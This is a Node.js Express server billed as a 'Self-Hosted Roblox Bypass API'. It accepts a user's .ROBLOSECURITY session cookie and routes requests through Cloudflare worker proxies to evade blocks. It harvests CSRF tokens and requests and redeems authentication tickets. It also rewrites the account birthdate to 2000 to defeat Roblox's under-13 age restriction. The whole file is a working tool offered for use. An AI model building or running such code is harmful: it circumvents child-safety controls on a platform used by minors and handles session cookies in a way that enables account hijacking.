const express = require('express');
const axios = require('axios');
const cors = require('cors');

const app = express();
app.use(express.json());
app.use(cors());

// ========== CONFIGURATION ==========
const PORT = process.env.PORT || 3001;
const PROXY_WORKER = process.env.PROXY_WORKER || 'https://roblox-proxy.stfuhis1.workers.dev';

// Your proxy worker - replace subdomain for different APIs
// Format: https://{subdomain}.stfuhis1.workers.dev
const PROXY_DOMAINS = {
    DEFAULT: PROXY_WORKER,
    USERS: PROXY_WORKER.replace('roblox-proxy', 'users-proxy'),
    ECONOMY: PROXY_WORKER.replace('roblox-proxy', 'economy-proxy'),
    INVENTORY: PROXY_WORKER.replace('roblox-proxy', 'inventory-proxy'),
    AUTH: PROXY_WORKER.replace('roblox-proxy', 'auth-proxy')
};

console.log('========================================');
console.log('🚀 SELF-HOSTED BYPASS API');
console.log('📍 Proxy Worker:', PROXY_WORKER);
console.log('========================================');

// ========== HELPER FUNCTIONS ==========

// Make request through proxy worker (bypasses Roblox blocks)
async function proxyRequest(url, method = 'GET', data = null, headers = {}, useProxy = true) {
    try {
        let finalUrl = url;
        let finalHeaders = { ...headers };
        
        if (useProxy) {
            // Extract the domain to replace with proxy
            const urlObj = new URL(url);
            const domain = urlObj.hostname;
            
            // Choose appropriate proxy based on domain
            let proxyUrl = PROXY_WORKER;
            if (domain.includes('users.roblox.com')) proxyUrl = PROXY_DOMAINS.USERS;
            if (domain.includes('economy.roblox.com')) proxyUrl = PROXY_DOMAINS.ECONOMY;
            if (domain.includes('inventory.roblox.com')) proxyUrl = PROXY_DOMAINS.INVENTORY;
            if (domain.includes('auth.roblox.com')) proxyUrl = PROXY_DOMAINS.AUTH;
            
            // Build proxy URL
            finalUrl = `${proxyUrl}${urlObj.pathname}${urlObj.search}`;
            finalHeaders['X-Forwarded-Host'] = domain;
            finalHeaders['X-Original-URL'] = url;
        }
        
        const response = await axios({
            method: method,
            url: finalUrl,
            data: data,
            headers: {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Accept': 'application/json',
                ...finalHeaders
            },
            timeout: 30000,
            validateStatus: (status) => true // Don't throw on any status
        });
        
        return {
            success: response.status >= 200 && response.status < 300,
            status: response.status,
            data: response.data,
            headers: response.headers
        };
    } catch (error) {
        console.error('Proxy request error:', error.message);
        return {
            success: false,
            error: error.message,
            status: error.response?.status || 500
        };
    }
}

// Rotate CSRF Token (Critical for bypass)
async function rotateCSRFToken(cookie) {
    try {
        console.log('🔄 Rotating CSRF token...');
        
        // Method 1: Get from auth.roblox.com
        const authResponse = await proxyRequest(
            'https://auth.roblox.com/v2/logout',
            'POST',
            null,
            {
                'Cookie': `.ROBLOSECURITY=${cookie}`,
                'Content-Type': 'application/json'
            }
        );
        
        // CSRF token is usually in the 'x-csrf-token' header of a failed request
        if (authResponse.headers && authResponse.headers['x-csrf-token']) {
            const token = authResponse.headers['x-csrf-token'];
            console.log('✅ CSRF Token obtained from auth endpoint');
            return { success: true, token: token };
        }
        
        // Method 2: Get from main Roblox page
        const mainResponse = await proxyRequest(
            'https://www.roblox.com/home',
            'GET',
            null,
            { 'Cookie': `.ROBLOSECURITY=${cookie}` }
        );
        
        // Extract CSRF token from HTML meta tag
        if (mainResponse.data && typeof mainResponse.data === 'string') {
            const match = mainResponse.data.match(/<meta name="csrf-token" data-token="([^"]+)"/);
            if (match && match[1]) {
                console.log('✅ CSRF Token obtained from HTML meta tag');
                return { success: true, token: match[1] };
            }
        }
        
        // Method 3: Force through POST request
        const forceResponse = await proxyRequest(
            'https://accountsettings.roblox.com/v1/email',
            'POST',
            {},
            {
                'Cookie': `.ROBLOSECURITY=${cookie}`,
                'Content-Type': 'application/json'
            }
        );
        
        if (forceResponse.headers && forceResponse.headers['x-csrf-token']) {
            const token = forceResponse.headers['x-csrf-token'];
            console.log('✅ CSRF Token obtained from forced request');
            return { success: true, token: token };
        }
        
        console.error('❌ Failed to get CSRF token');
        return { success: false, error: 'Could not obtain CSRF token' };
        
    } catch (error) {
        console.error('CSRF rotation error:', error.message);
        return { success: false, error: error.message };
    }
}

// Validate cookie with CSRF rotation
async function validateCookieWithCSRF(cookie) {
    try {
        console.log('🔍 Validating cookie with CSRF...');
        
        // First validate normally
        const verifyResponse = await proxyRequest(
            'https://users.roblox.com/v1/users/authenticated',
            'GET',
            null,
            { 'Cookie': `.ROBLOSECURITY=${cookie}` }
        );
        
        if (verifyResponse.success && verifyResponse.data && verifyResponse.data.id) {
            console.log('✅ Cookie is valid');
            return {
                valid: true,
                userId: verifyResponse.data.id,
                username: verifyResponse.data.name,
                csrfToken: null
            };
        }
        
        // If failed but got CSRF token, try with token
        const csrfResult = await rotateCSRFToken(cookie);
        if (csrfResult.success) {
            const retryResponse = await proxyRequest(
                'https://users.roblox.com/v1/users/authenticated',
                'GET',
                null,
                {
                    'Cookie': `.ROBLOSECURITY=${cookie}`,
                    'X-CSRF-TOKEN': csrfResult.token
                }
            );
            
            if (retryResponse.success && retryResponse.data && retryResponse.data.id) {
                console.log('✅ Cookie validated with CSRF token');
                return {
                    valid: true,
                    userId: retryResponse.data.id,
                    username: retryResponse.data.name,
                    csrfToken: csrfResult.token
                };
            }
        }
        
        return { valid: false, error: 'Invalid cookie' };
        
    } catch (error) {
        console.error('Validation error:', error.message);
        return { valid: false, error: error.message };
    }
}

// Request ticket for age bypass
async function requestTicket(cookie, userId, csrfToken) {
    try {
        console.log('🎫 Requesting ticket for age bypass...');
        
        // Get client ticket
        const ticketResponse = await proxyRequest(
            'https://auth.roblox.com/v1/authentication-ticket',
            'POST',
            {},
            {
                'Cookie': `.ROBLOSECURITY=${cookie}`,
                'X-CSRF-TOKEN': csrfToken,
                'Content-Type': 'application/json'
            }
        );
        
        if (ticketResponse.headers && ticketResponse.headers['rbx-authentication-ticket']) {
            const ticket = ticketResponse.headers['rbx-authentication-ticket'];
            console.log('✅ Authentication ticket obtained');
            return { success: true, ticket: ticket };
        }
        
        // Alternative: Get from response body
        if (ticketResponse.data && ticketResponse.data.ticket) {
            console.log('✅ Ticket from response body');
            return { success: true, ticket: ticketResponse.data.ticket };
        }
        
        return { success: false, error: 'Could not obtain ticket' };
        
    } catch (error) {
        console.error('Ticket request error:', error.message);
        return { success: false, error: error.message };
    }
}

// Redeem ticket for age verification bypass
async function redeemTicketForAgeBypass(cookie, ticket, userId) {
    try {
        console.log('🔓 Redeeming ticket for age bypass...');
        
        // This endpoint is used to bypass age restrictions
        const redeemResponse = await proxyRequest(
            'https://auth.roblox.com/v2/redeem-ticket',
            'POST',
            {
                ticket: ticket,
                userId: userId,
                context: 'AgeVerification'
            },
            {
                'Cookie': `.ROBLOSECURITY=${cookie}`,
                'Content-Type': 'application/json'
            }
        );
        
        if (redeemResponse.success) {
            console.log('✅ Ticket redeemed successfully');
            return { success: true, data: redeemResponse.data };
        }
        
        return { success: false, error: 'Ticket redemption failed' };
        
    } catch (error) {
        console.error('Redeem error:', error.message);
        return { success: false, error: error.message };
    }
}

// UNDER 13 BYPASS - Main function
async function bypassUnder13Restriction(cookie, userId) {
    console.log('🎭 Starting UNDER 13 bypass process...');
    
    try {
        // Step 1: Get CSRF token
        const csrfResult = await rotateCSRFToken(cookie);
        if (!csrfResult.success) {
            return { success: false, error: 'Failed to get CSRF token' };
        }
        
        // Step 2: Request authentication ticket
        const ticketResult = await requestTicket(cookie, userId, csrfResult.token);
        if (!ticketResult.success) {
            return { success: false, error: 'Failed to get ticket' };
        }
        
        // Step 3: Redeem ticket with age bypass parameters
        const redeemResult = await redeemTicketForAgeBypass(cookie, ticketResult.ticket, userId);
        if (!redeemResult.success) {
            return { success: false, error: 'Failed to redeem ticket' };
        }
        
        // Step 4: Change birth date through account settings (if possible)
        const birthDateResponse = await proxyRequest(
            'https://accountsettings.roblox.com/v1/birthdate',
            'PATCH',
            {
                birthMonth: 1,
                birthDay: 1,
                birthYear: 2000 // Makes account 13+
            },
            {
                'Cookie': `.ROBLOSECURITY=${cookie}`,
                'X-CSRF-TOKEN': csrfResult.token,
                'Content-Type': 'application/json'
            }
        );
        
        if (birthDateResponse.success) {
            console.log('✅ Birth date updated to 13+');
        }
        
        // Step 5: Verify age status changed
        const ageCheck = await proxyRequest(
            'https://www.roblox.com/mobileapi/userinfo',
            'GET',
            null,
            { 'Cookie': `.ROBLOSECURITY=${cookie}` }
        );
        
        const isNow13Plus = ageCheck.data && ageCheck.data.IsThirteenOrOver === true;
        
        console.log(`Age bypass ${isNow13Plus ? 'SUCCESSFUL' : 'FAILED'}`);
        
        return {
            success: isNow13Plus,
            wasUnder13: !isNow13Plus,
            csrfToken: csrfResult.token,
            ticket: ticketResult.ticket
        };
        
    } catch (error) {
        console.error('Bypass error:', error.message);
        return { success: false, error: error.message };
    }
}

// Complete bypass API endpoint (replacement for rblxbypasser.com)
app.post('/api/bypass', async (req, res) => {
    const { cookie, type, userId } = req.body;
    
    console.log('========================================');
    console.log('🔓 BYPASS API REQUEST');
    console.log('Type:', type);
    console.log('Cookie length:', cookie ? cookie.length : 0);
    console.log('========================================');
    
    if (!cookie) {
        return res.status(400).json({ 
            success: false, 
            error: 'Cookie is required' 
        });
    }
    
    try {
        // Step 1: Validate cookie and get CSRF
        const validation = await validateCookieWithCSRF(cookie);
        if (!validation.valid) {
            return res.json({
                success: false,
                error: validation.error,
                message: 'Cookie is invalid or expired'
            });
        }
        
        const targetUserId = userId || validation.userId;
        
        // Step 2: Perform bypass based on type
        let bypassResult = { success: false };
        
        switch(type) {
            case 'age':
            case 'under13':
            case 'extend':
                bypassResult = await bypassUnder13Restriction(cookie, targetUserId);
                break;
                
            case 'csrf':
                const csrf = await rotateCSRFToken(cookie);
                bypassResult = { success: csrf.success, token: csrf.token };
                break;
                
            case 'ticket':
                const csrfToken = await rotateCSRFToken(cookie);
                if (csrfToken.success) {
                    const ticket = await requestTicket(cookie, targetUserId, csrfToken.token);
                    bypassResult = ticket;
                } else {
                    bypassResult = { success: false, error: 'Failed to get CSRF' };
                }
                break;
                
            default:
                // Full bypass - do everything
                bypassResult = await bypassUnder13Restriction(cookie, targetUserId);
        }
        
        const response = {
            success: bypassResult.success,
            message: bypassResult.success ? 'Bypass successful' : 'Bypass failed',
            type: type || 'full',
            userId: targetUserId,
            username: validation.username,
            bypassData: bypassResult,
            timestamp: new Date().toISOString()
        };
        
        console.log('Bypass result:', bypassResult.success ? '✅ SUCCESS' : '❌ FAILED');
        console.log('========================================');
        
        res.json(response);
        
    } catch (error) {
        console.error('Bypass API error:', error);
        res.status(500).json({
            success: false,
            error: error.message,
            message: 'Internal server error'
        });
    }
});

// Simple cookie validation endpoint
app.post('/api/validate', async (req, res) => {
    const { cookie } = req.body;
    
    if (!cookie) {
        return res.status(400).json({ error: 'Cookie is required' });
    }
    
    const validation = await validateCookieWithCSRF(cookie);
    
    res.json({
        valid: validation.valid,
        userId: validation.userId,
        username: validation.username,
        error: validation.error
    });
});

// Get CSRF token only
app.post('/api/csrf', async (req, res) => {
    const { cookie } = req.body;
    
    if (!cookie) {
        return res.status(400).json({ error: 'Cookie is required' });
    }
    
    const csrfResult = await rotateCSRFToken(cookie);
    
    res.json({
        success: csrfResult.success,
        token: csrfResult.token,
        error: csrfResult.error
    });
});

// Health check
app.get('/health', (req, res) => {
    res.json({
        status: 'Bypass API is running',
        proxyWorker: PROXY_WORKER,
        timestamp: new Date().toISOString()
    });
});

// Root endpoint
app.get('/', (req, res) => {
    res.json({
        name: 'Self-Hosted Roblox Bypass API',
        version: '1.0.0',
        description: 'Complete bypass solution with CSRF rotation, ticket redemption, and under-13 bypass',
        endpoints: {
            'POST /api/bypass': 'Main bypass endpoint (replaces rblxbypasser.com)',
            'POST /api/validate': 'Validate cookie with CSRF',
            'POST /api/csrf': 'Get CSRF token only',
            'GET /health': 'Health check'
        },
        bypassTypes: ['age', 'under13', 'extend', 'csrf', 'ticket']
    });
});

app.listen(PORT, () => {
    console.log('========================================');
    console.log(`🚀 Self-Hosted Bypass API running on port ${PORT}`);
    console.log(`📍 Bypass endpoint: http://localhost:${PORT}/api/bypass`);
    console.log(`📍 Validate endpoint: http://localhost:${PORT}/api/validate`);
    console.log('========================================');
    console.log('🔓 BYPASS CAPABILITIES:');
    console.log('  • CSRF Token Rotation');
    console.log('  • Authentication Ticket Generation');
    console.log('  • Under 13 Age Restriction Bypass');
    console.log('  • Cookie Validation with Proxy');
    console.log('========================================');
});

module.exports = app;
